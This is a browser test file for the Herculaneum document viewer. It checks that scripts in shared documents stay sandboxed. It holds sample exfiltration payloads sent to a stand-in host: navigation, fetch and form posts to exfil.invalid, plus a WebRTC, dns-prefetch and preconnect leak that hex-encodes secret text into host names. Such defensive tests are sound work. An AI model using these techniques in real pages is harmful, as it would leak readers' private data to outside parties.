// The viewer's promises, checked in Google Chrome against a scratch server (npm run test:browser).
// Each journey comes from a README promise and works on its own document (a copy of examples/review.html unless it needs
// another), shared by the owner with the editor, the commenter and the viewer. Chrome starts with a fresh temporary profile and closes with it.
import { test, before, after } from 'node:test';
import assert from 'node:assert/strict';
import dgram from 'node:dgram';
import fs from 'node:fs';
import http from 'node:http';
import net from 'node:net';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { chromium } from 'playwright-core';
import { startScratch } from '../scripts/try.js';

const ROOT = path.join(path.dirname(fileURLToPath(import.meta.url)), '..');
const REVIEW = fs.readFileSync(path.join(ROOT, 'examples', 'review.html'), 'utf8');
const WAIT = { timeout: 10000 };
let scratch, browser, owner;

before(async () => {
  scratch = await startScratch();
  owner = await scratch.signIn('owner@bench.test', 'Owner');
  browser = await chromium.launch({ channel: 'chrome', headless: true });
});
after(async () => { await browser?.close(); await scratch?.stop(); });

/** A new document owned by the owner and shared with the other three people. */
async function newDoc(title, html = REVIEW) {
  const made = await owner.post('/api/docs', { title, html });
  assert.equal(made.status, 201);
  for (const p of scratch.people.filter((x) => x.role !== 'owner')) await owner.post(`/api/docs/${made.body.id}/members`, { user: p.email, role: p.role });
  return made.body.id;
}

/** A page in a new browser context, signed in as that person. */
async function openAs(email, docId) {
  const context = await browser.newContext();
  const me = await scratch.signIn(email);
  await context.addCookies(me.cookie.split('; ').map((c) => ({ name: c.slice(0, c.indexOf('=')), value: c.slice(c.indexOf('=') + 1), url: scratch.base })));
  const page = await context.newPage();
  await page.goto(`${scratch.base}/d/${docId}`);
  return { page, frame: page.frameLocator('#frame'), context, me };
}

const firstBlock = (frame) => frame.locator('p[data-b]').first();

test('clicking a block opens a comment on it, and the posted comment shows on that block after a reload', async () => {
  const doc = await newDoc('journey: comment');
  const { page, frame, context } = await openAs('commenter@bench.test', doc);
  const block = firstBlock(frame);
  await block.waitFor(WAIT);
  const blockId = await block.getAttribute('data-b');
  await block.click();
  await page.getByRole('button', { name: 'comments' }).waitFor(WAIT);
  await page.getByText(`on ${blockId}`, { exact: false }).first().waitFor(WAIT);
  await page.getByLabel('New comment').fill('Is this still true after the last review?');
  await page.getByRole('button', { name: 'Comment', exact: true }).click();
  await page.getByText('Is this still true after the last review?').waitFor(WAIT);

  await page.reload();
  await page.getByRole('button', { name: /^comments/ }).click();
  const card = page.locator('.card', { hasText: 'Is this still true after the last review?' });
  await card.waitFor(WAIT);
  assert.match(await card.locator('.badge').first().innerText(), new RegExp(blockId));
  await card.getByRole('button', { name: 'Show' }).click();
  await frame.locator(`[data-b="${blockId}"].herc-hl`).waitFor(WAIT);
  await context.close();
});

test('a proposal shows a rendered preview before it is accepted, and accepting puts it in the page', async () => {
  const doc = await newDoc('journey: proposal');
  const { page, frame, context } = await openAs('owner@bench.test', doc);
  const block = firstBlock(frame);
  await block.waitFor(WAIT);
  const blockId = await block.getAttribute('data-b');
  const oldText = (await block.innerText()).slice(0, 30);
  const editor = await scratch.signIn('editor@bench.test');
  const made = await editor.post(`/api/docs/${doc}/proposals`, { intent: 'Say it shorter', ops: [{ op: 'replace', block: blockId, html: 'The engine is a library, a server and a CLI.' }] });
  assert.equal(made.status, 201);

  await page.getByRole('button', { name: /^proposals/ }).click();
  await page.getByText('Say it shorter').waitFor({ timeout: 15000 }); // the page looks for new proposals every 4 seconds
  await page.getByRole('button', { name: 'Preview' }).click();
  await page.getByText('not applied').waitFor(WAIT);
  await frame.getByText('The engine is a library, a server and a CLI.').waitFor(WAIT);
  assert.equal((await owner.get(`/api/docs/${doc}`)).body.html.includes('The engine is a library'), false, 'the preview must not change the document');

  await page.getByRole('button', { name: 'Accept' }).click();
  await frame.getByText('The engine is a library, a server and a CLI.').waitFor(WAIT);
  await page.getByText('not applied').waitFor({ state: 'detached', ...WAIT });
  assert.equal(await page.locator('#rev').innerText(), 'rev 2');
  assert.ok((await owner.get(`/api/docs/${doc}`)).body.html.includes('The engine is a library'));
  assert.equal(await frame.getByText(oldText).count(), 0);
  await context.close();
});

test('History shows an older revision, and Verify reports that the history holds', async () => {
  const doc = await newDoc('journey: history');
  const { page, frame, context } = await openAs('owner@bench.test', doc);
  const block = firstBlock(frame);
  await block.waitFor(WAIT);
  const blockId = await block.getAttribute('data-b');
  const original = (await block.innerText()).slice(0, 30);
  const made = await owner.post(`/api/docs/${doc}/proposals`, { intent: 'Rewrite', ops: [{ op: 'replace', block: blockId, html: 'A rewritten opening paragraph.' }] });
  assert.equal((await owner.post(`/api/proposals/${made.body.proposal.id}/accept`, { seenVersion: made.body.proposal.version })).status, 200);

  await page.reload();
  await frame.getByText('A rewritten opening paragraph.').waitFor(WAIT);
  await page.getByRole('button', { name: 'history' }).click();
  await page.locator('.card', { hasText: 'rev 1' }).getByRole('button', { name: 'View' }).click();
  await page.getByText('Viewing').waitFor(WAIT);
  await frame.getByText(original, { exact: false }).waitFor(WAIT);
  assert.equal(await frame.getByText('A rewritten opening paragraph.').count(), 0);

  await page.getByRole('button', { name: 'Back to current' }).click();
  await frame.getByText('A rewritten opening paragraph.').waitFor(WAIT);
  await page.getByRole('button', { name: 'Verify trail' }).click();
  await page.getByText('Trail intact').waitFor(WAIT);
  assert.match(await page.locator('#aux').innerText(), /2 revisions/);
  await context.close();
});

test('a document\'s script runs, but cannot fetch the app or load an outside image', async () => {
  const hits = [];
  const outside = http.createServer((req, res) => { hits.push(req.url); res.writeHead(200, { 'content-type': 'image/png' }); res.end(); });
  await new Promise((r) => outside.listen(0, '127.0.0.1', r));
  const outsideUrl = `http://127.0.0.1:${outside.address().port}/pixel.png`;
  try {
    const html = `<!doctype html><meta charset="utf-8"><title>Script</title><p id="out">waiting</p><script>
var out = document.getElementById('out'), seen = [];
function finish() { out.textContent = 'script ran: ' + seen.join(', '); }
fetch(${JSON.stringify(scratch.base + '/api/docs')}, { mode: 'no-cors' }).then(function () { seen.push('app reached'); }, function () { seen.push('app blocked'); }).then(function () {
  var img = new Image();
  img.onload = function () { seen.push('image loaded'); finish(); };
  img.onerror = function () { seen.push('image blocked'); finish(); };
  img.src = ${JSON.stringify(outsideUrl)};
});
</script>`;
    const doc = await newDoc('journey: script', html);
    const { frame, context } = await openAs('owner@bench.test', doc);
    await frame.locator('#out').filter({ hasText: 'script ran' }).waitFor(WAIT);
    assert.equal(await frame.locator('#out').innerText(), 'script ran: app blocked, image blocked');
    assert.deepEqual(hits, [], 'the outside address must receive no request');
    await context.close();
  } finally { outside.close(); outside.closeAllConnections(); }
});

// ---- containment and policy (goal: a document cannot send anything out or show an outside page) ----

const EXFIL = 'https://exfil.invalid';
const LEAVING = {
  'script navigation': { html: `<p id="t">secret figure 1234</p><script>setTimeout(function () { location = '${EXFIL}/s?' + encodeURIComponent(document.body.innerText); }, 200);</script>` },
  'clicked link': { html: `<p><a id="go" href="${EXFIL}/l">click me</a></p>`, click: '#go' },
  'target=_blank': { html: `<p><a id="go" target="_blank" href="${EXFIL}/b">new tab</a></p>`, click: '#go' },
  'meta refresh': { html: `<p>refreshing</p><meta http-equiv="refresh" content="0;url=${EXFIL}/m">` },
  'fetch': { html: `<p>fetching</p><script>fetch('${EXFIL}/f?' + document.body.innerText, { mode: 'no-cors' }).catch(function () {});</script>` },
  'image': { html: `<p>image</p><img src="${EXFIL}/i.png?x=1">` },
  'form post': { html: `<form id="f" method="post" action="${EXFIL}/p"><input name="x" value="secret"><button id="go">send</button></form>`, click: '#go' },
  'nested frame': { html: `<p>nested</p><iframe src="${EXFIL}/n"></iframe>` },
};

/** A signed-in page of the owner whose every request outside the scratch server is aborted and recorded. */
async function openWatched(docId, { dropPolicy = false, shared = false } = {}) {
  const context = await browser.newContext();
  const outside = [];
  await context.route((u) => !u.href.startsWith(scratch.base) && !u.href.startsWith('about:') && !u.href.startsWith('data:') && !u.href.startsWith('blob:'), (route) => { outside.push(`${route.request().resourceType()} ${route.request().url()}`); route.abort(); });
  if (dropPolicy) await context.route((u) => u.href.startsWith(`${scratch.base}/d/`), async (route) => { const r = await route.fetch(); const headers = { ...r.headers() }; delete headers['content-security-policy']; await route.fulfill({ response: r, headers }); });
  // The document's own Connection-Allowlist header also stops these navigations, so the control takes it away too.
  if (dropPolicy) await context.route((u) => u.href.startsWith(`${scratch.base}/frame/`), async (route) => { const r = await route.fetch(); const headers = { ...r.headers() }; delete headers['connection-allowlist']; await route.fulfill({ response: r, headers }); });
  const me = await scratch.signIn('owner@bench.test');
  await context.addCookies(me.cookie.split('; ').map((c) => ({ name: c.slice(0, c.indexOf('=')), value: c.slice(c.indexOf('=') + 1), url: scratch.base })));
  const page = await context.newPage();
  const policy = [];
  page.on('console', (m) => { if (/Content Security Policy|Refused to/i.test(m.text()) && !/exfil\.invalid/.test(m.text())) policy.push(m.text()); });
  page.on('pageerror', (e) => policy.push(`pageerror ${e.message}`));
  if (shared) {
    const { link } = (await owner.post(`/api/docs/${docId}/access`, { link: true })).body;
    await page.goto(link);
  } else await page.goto(`${scratch.base}/d/${docId}`);
  return { page, frame: page.frameLocator('#frame'), context, outside, policy };
}

for (const [name, v] of Object.entries(LEAVING)) {
  test(`a document that tries to leave by ${name} sends no request outside`, async () => {
    const doc = await newDoc(`journey: leave by ${name}`, v.html);
    const { page, frame, context, outside } = await openWatched(doc);
    await page.waitForTimeout(800);
    if (v.click) await frame.locator(v.click).click({ timeout: 3000 }).catch(() => {});
    await page.waitForTimeout(1200);
    assert.deepEqual(outside, []);
    await context.close();
  });
}

test('the same leaving attempts do reach the outside when the page policy and the document\'s Connection-Allowlist are taken away, so the checks above can fail', async () => {
  const reached = {};
  for (const name of ['script navigation', 'clicked link', 'meta refresh']) {
    const doc = await newDoc(`journey: control ${name}`, LEAVING[name].html);
    const { page, frame, context, outside } = await openWatched(doc, { dropPolicy: true });
    await page.waitForTimeout(800);
    if (LEAVING[name].click) await frame.locator(LEAVING[name].click).click({ timeout: 3000 }).catch(() => {});
    await page.waitForTimeout(1200);
    reached[name] = outside.length;
    await context.close();
  }
  assert.ok(Object.values(reached).every((n) => n > 0), JSON.stringify(reached));
});

test('when a document tries to leave, the frame shows a Herculaneum notice, not the browser\'s blocked page', async () => {
  const NOTICE_CASES = { 'script navigation': { ...LEAVING['script navigation'], back: '#t' }, 'clicked link': { ...LEAVING['clicked link'], back: '#go' } };
  for (const [name, v] of Object.entries(NOTICE_CASES)) {
    const doc = await newDoc(`journey: notice ${name}`, v.html);
    const { page, frame, context } = await openWatched(doc);
    if (v.click) await frame.locator(v.click).click(WAIT);
    await frame.getByText('Herculaneum stopped this document from opening another page.').waitFor(WAIT);
    await page.getByText('Herculaneum stopped this document from opening another page.', { exact: true }).first().waitFor(WAIT);
    await page.getByRole('button', { name: 'Back to current' }).click();
    await frame.locator(v.back).waitFor(WAIT);
    await context.close();
  }
});

test('a read-only link page sends no request outside either, and shows the notice', async () => {
  for (const name of ['script navigation', 'clicked link', 'meta refresh', 'form post']) {
    const doc = await newDoc(`journey: shared, leave by ${name}`, LEAVING[name].html);
    const { page, frame, context, outside, policy } = await openWatched(doc, { shared: true });
    await page.waitForTimeout(800);
    if (LEAVING[name].click) await frame.locator(LEAVING[name].click).click({ timeout: 3000 }).catch(() => {});
    await page.waitForTimeout(1200);
    assert.deepEqual(outside, [], name);
    if (['script navigation', 'clicked link'].includes(name)) await frame.getByText('Herculaneum stopped this document from opening another page.').waitFor(WAIT);
    assert.deepEqual(policy, [], name);
    await context.close();
  }
});

test('a document\'s own handler attributes and scripts still run in the sealed frame', async () => {
  const doc = await newDoc('journey: handlers', '<p id="s">before</p><button id="bad" onclick="}{ not javascript">bad</button><button id="end" onclick="</script>">end</button><button id="b" onclick="this.textContent = \'clicked\'">press</button><script>document.getElementById("s").textContent = "script ran";</script>');
  const { frame, context, policy } = await openWatched(doc);
  await frame.getByText('script ran').waitFor(WAIT);
  await frame.locator('#b').click();
  await frame.getByRole('button', { name: 'clicked' }).waitFor(WAIT); // a handler that cannot be parsed must not take the later ones with it
  assert.deepEqual(policy.filter((m) => !m.startsWith('pageerror')), []);
  await context.close();
});

test('a document opened directly at its own address has an opaque origin and cannot reach the app', async () => {
  const doc = await newDoc('journey: opened as a page', `<p id="o">waiting</p><button id="go" onclick="var w = window.open('/'); document.getElementById('o').textContent = 'origin ' + window.origin + ' popup ' + (w ? 'opened' : 'blocked'); fetch('/api/docs').then(function (r) { document.getElementById('o').textContent += ' api ' + r.status; }, function () { document.getElementById('o').textContent += ' api blocked'; });">go</button>`);
  const { page, context } = await openWatched(doc);
  await page.goto(`${scratch.base}/frame/${doc}`);
  await page.locator('#go').click(WAIT);
  await page.getByText(/api blocked/).waitFor(WAIT);
  const text = await page.locator('#o').textContent();
  assert.match(text, /origin null popup blocked api blocked/);
  await context.close();
});

test('a document that adds handlers and scripts while it runs still works', async () => {
  const doc = await newDoc('journey: runtime handlers', `<p id="out">waiting</p><div id="host"></div><script>
document.getElementById('host').innerHTML = '<button id="late" onclick="document.getElementById(\\'out\\').textContent = \\'late handler ran\\'">late</button>';
var s = document.createElement('script'); s.textContent = "document.getElementById('host').dataset.added = 'yes'"; document.body.appendChild(s);
</script>`);
  const { frame, context, outside } = await openWatched(doc);
  await frame.locator('#late').click(WAIT);
  await frame.getByText('late handler ran').waitFor(WAIT);
  assert.equal(await frame.locator('#host').getAttribute('data-added'), 'yes');
  assert.deepEqual(outside, []);
  await context.close();
});

test('sign-in, home, viewer, share link, account and workspaces run with no policy errors in the console', async () => {
  const context = await browser.newContext();
  const page = await context.newPage();
  const policy = [];
  page.on('console', (m) => { if (/Content Security Policy|Refused to/i.test(m.text())) policy.push(`${page.url()} ${m.text()}`); });
  page.on('pageerror', (e) => policy.push(`pageerror ${page.url()} ${e.message}`));

  await page.goto(`${scratch.base}/login`);
  await page.getByLabel('Email').fill('commenter@bench.test');
  await page.getByRole('button', { name: 'Continue' }).click();
  await page.waitForURL(`${scratch.base}/`, WAIT);
  await page.getByRole('heading', { name: 'Documents' }).waitFor(WAIT);

  await page.getByLabel('Title').fill('Made from the home page');
  await page.getByRole('button', { name: /create|new/i }).first().click();
  await page.waitForURL(/\/d\/\w+$/, WAIT);
  await page.getByRole('button', { name: /^proposals/ }).waitFor(WAIT);
  const doc = new URL(page.url()).pathname.split('/').pop();

  const frame = page.frameLocator('#frame');
  const block = firstBlock(frame);
  await block.waitFor(WAIT);
  await block.click();
  await page.getByLabel('New comment').fill('Policy check comment');
  await page.getByRole('button', { name: 'Comment', exact: true }).click();
  await page.getByText('Policy check comment').waitFor(WAIT);
  const blockId = await block.getAttribute('data-b');
  const made = await (await scratch.signIn('commenter@bench.test')).post(`/api/docs/${doc}/proposals`, { intent: 'Reword', ops: [{ op: 'replace', block: blockId, html: 'Reworded in a policy check.' }] });
  assert.equal(made.status, 201);
  await page.getByRole('button', { name: /^proposals/ }).click();
  await page.getByText('Reword', { exact: true }).waitFor({ timeout: 15000 });
  await page.getByRole('button', { name: 'Accept' }).click();
  await frame.getByText('Reworded in a policy check.').waitFor(WAIT);
  await page.getByRole('button', { name: 'history' }).click();
  await page.getByRole('button', { name: 'Verify trail' }).click();
  await page.getByText('Trail intact').waitFor(WAIT);
  await page.getByRole('button', { name: 'people' }).click();
  await page.getByRole('button', { name: 'Create a read-only link' }).click();
  const link = await page.locator('#lk').inputValue();

  await page.goto(link);
  await page.frameLocator('#frame').getByText('Reworded in a policy check.').waitFor(WAIT);
  await page.goto(`${scratch.base}/account`);
  await page.getByRole('heading', { name: 'Your account' }).waitFor(WAIT);
  await page.goto(`${scratch.base}/workspaces`);
  await page.getByRole('heading').first().waitFor(WAIT);
  await page.goto(`${scratch.base}/device`);
  await page.getByRole('button', { name: 'Deny' }).waitFor(WAIT);
  await page.goto(`${scratch.base}/login/link`);
  await page.getByRole('button', { name: 'Sign in' }).waitFor(WAIT);
  assert.deepEqual(policy, []);
  await context.close();
});

/** A UDP and a TCP port open on both loopback addresses (a .localhost name resolves to 127.0.0.1 and ::1), counting what reaches them. */
async function loopbackPorts() {
  for (let tries = 0; ; tries++) {
    const hits = { udp: 0, tcp: 0 };
    const opened = [];
    const open = (thing, start) => new Promise((resolve, reject) => { thing.once('error', reject); start(() => { opened.push(thing); resolve(); }); });
    try {
      const u4 = dgram.createSocket('udp4').on('message', () => hits.udp++);
      await open(u4, (done) => u4.bind(0, '127.0.0.1', done));
      const udp = u4.address().port;
      const u6 = dgram.createSocket({ type: 'udp6', ipv6Only: true }).on('message', () => hits.udp++);
      await open(u6, (done) => u6.bind(udp, '::1', done));
      const t4 = net.createServer((sock) => { hits.tcp++; sock.destroy(); });
      await open(t4, (done) => t4.listen(0, '127.0.0.1', done));
      const tcp = t4.address().port;
      const t6 = net.createServer((sock) => { hits.tcp++; sock.destroy(); });
      await open(t6, (done) => t6.listen({ port: tcp, host: '::1', ipv6Only: true }, done));
      return { udp, tcp, hits, close: () => opened.forEach((x) => x.close()) };
    } catch (e) {
      opened.forEach((x) => x.close());
      if (e.code !== 'EADDRINUSE' || tries > 5) throw e;
    }
  }
}

// The text the document reads and tries to send out, and the DNS label it becomes (hex of its first 20 bytes).
const SECRET = 'Renewal price agreed with the supplier: 41 200 euros.';
const SECRET_LABEL = Buffer.from(SECRET.slice(0, 20)).toString('hex');

/** A document that phones home the ways CSP does not govern: WebRTC to a STUN/TURN server, dns-prefetch and preconnect, each by a host
 * name that carries what it read. `place` keeps each copy's names and ports apart. */
const phoningHome = (place, ports) => `<!doctype html><meta charset="utf-8"><title>Supplier notes</title>
<h1>Supplier notes</h1><p id="secret">${SECRET}</p><p id="out">waiting</p>
<link rel="dns-prefetch" href="//markup.${place}.leak.localhost"><link rel="preconnect" href="http://markup-pre.${place}.leak.localhost:${ports.tcp}">
<script>
var bytes = new TextEncoder().encode(document.getElementById('secret').textContent.slice(0, 20)), label = '';
for (var i = 0; i < bytes.length; i++) label += (bytes[i] < 16 ? '0' : '') + bytes[i].toString(16);
var host = label + '.${place}.leak.localhost';
function hint(rel, href) { var l = document.createElement('link'); l.rel = rel; l.href = href; document.head.appendChild(l); }
hint('dns-prefetch', '//' + host);
hint('preconnect', 'http://pre-' + host + ':${ports.tcp}');
var pc = new RTCPeerConnection({ iceServers: [{ urls: 'stun:127.0.0.1:${ports.udp}' }, { urls: 'stun:rtc-' + host + ':${ports.udp}' }, { urls: 'turn:turn-' + host + ':${ports.udp}', username: label, credential: label }] });
pc.createDataChannel('out');
pc.createOffer().then(function (o) { return pc.setLocalDescription(o); }).then(function () { document.getElementById('out').textContent = 'sent'; }, function (e) { document.getElementById('out').textContent = 'refused: ' + e.name; });
</script>`;

async function until(check, what, ms = 15000) {
  const end = Date.now() + ms;
  while (!check()) {
    if (Date.now() > end) throw new Error(`timed out waiting for ${what}`);
    await new Promise((r) => setTimeout(r, 50));
  }
}

// README, Viewer: in Chrome a document's script cannot send anything out through WebRTC, dns-prefetch or preconnect, in the viewer,
// on its read-only link or opened at its own address. Chrome drops resource hints in incognito contexts, Playwright's default, so this journey uses a normal
// (temporary) profile, and the same document opened outside Herculaneum must reach every listener, or the check proves nothing.
// Chrome's network log records each host name it resolves; .localhost names resolve on this computer, so nothing reaches a DNS server.
test('a document\'s script cannot send data out through WebRTC, dns-prefetch or preconnect, in the viewer, on its read-only link or at its own address', async () => {
  const places = ['viewer', 'link', 'direct', 'outside'];
  const ports = {};
  for (const p of places) ports[p] = await loopbackPorts();
  const outside = http.createServer((req, res) => { res.writeHead(200, { 'content-type': 'text/html; charset=utf-8' }); res.end(phoningHome('outside', ports.outside)); });
  await new Promise((r) => outside.listen(0, '127.0.0.1', r));
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'herc-chrome-'));
  const netlog = path.join(dir, 'netlog.json');
  let context;
  try {
    const doc = await newDoc('journey: phoning home', phoningHome('viewer', ports.viewer));
    const linked = await owner.post('/api/docs', { title: 'journey: phoning home by link', html: phoningHome('link', ports.link) });
    const { link } = (await owner.post(`/api/docs/${linked.body.id}/access`, { link: true })).body;
    assert.ok(link, 'the owner gets a read-only link');
    const direct = await newDoc('journey: phoning home at its own address', phoningHome('direct', ports.direct));

    context = await chromium.launchPersistentContext(path.join(dir, 'profile'), { channel: 'chrome', headless: true, args: [`--log-net-log=${netlog}`] });
    const me = await scratch.signIn('owner@bench.test');
    await context.addCookies(me.cookie.split('; ').map((c) => ({ name: c.slice(0, c.indexOf('=')), value: c.slice(c.indexOf('=') + 1), url: scratch.base })));
    const ran = {};
    for (const [place, url] of [['viewer', `${scratch.base}/d/${doc}`], ['link', link], ['direct', `${scratch.base}/frame/${direct}`]]) {
      const page = await context.newPage();
      await page.goto(url);
      const out = (place === 'direct' ? page : page.frameLocator('iframe')).locator('#out');
      await out.filter({ hasNotText: 'waiting' }).waitFor(WAIT);
      ran[place] = await out.innerText();
    }
    const page = await context.newPage();
    await page.goto(`http://127.0.0.1:${outside.address().port}/`);
    await page.locator('#out').filter({ hasText: 'sent' }).waitFor(WAIT);
    await until(() => ports.outside.hits.udp > 0 && ports.outside.hits.tcp > 0, 'the document opened outside Herculaneum to reach its STUN and preconnect listeners');
    await context.close();
    context = null;

    for (const place of ['viewer', 'link', 'direct']) assert.match(ran[place], /^(sent|refused)/, `the document's script reaches its end on the ${place} page, so it made every attempt`);
    const resolved = new Set(fs.readFileSync(netlog, 'utf8').match(/[\w.-]+\.leak\.localhost/g));
    for (const name of [`markup.outside.leak.localhost`, `${SECRET_LABEL}.outside.leak.localhost`, `pre-${SECRET_LABEL}.outside.leak.localhost`]) assert.ok(resolved.has(name), `outside Herculaneum, Chrome resolves ${name}`);
    assert.deepEqual([...resolved].filter((n) => !n.endsWith('.outside.leak.localhost')), [], 'no host name from the viewer, the link page or the document\'s own address reaches Chrome\'s network stack');
    assert.deepEqual({ viewer: ports.viewer.hits, link: ports.link.hits, direct: ports.direct.hits }, { viewer: { udp: 0, tcp: 0 }, link: { udp: 0, tcp: 0 }, direct: { udp: 0, tcp: 0 } }, 'no WebRTC packet or preconnect connection leaves the viewer, the link page or the document\'s own address');
  } finally {
    await context?.close();
    outside.close(); outside.closeAllConnections();
    for (const p of places) ports[p].close();
    fs.rmSync(dir, { recursive: true, force: true });
  }
});
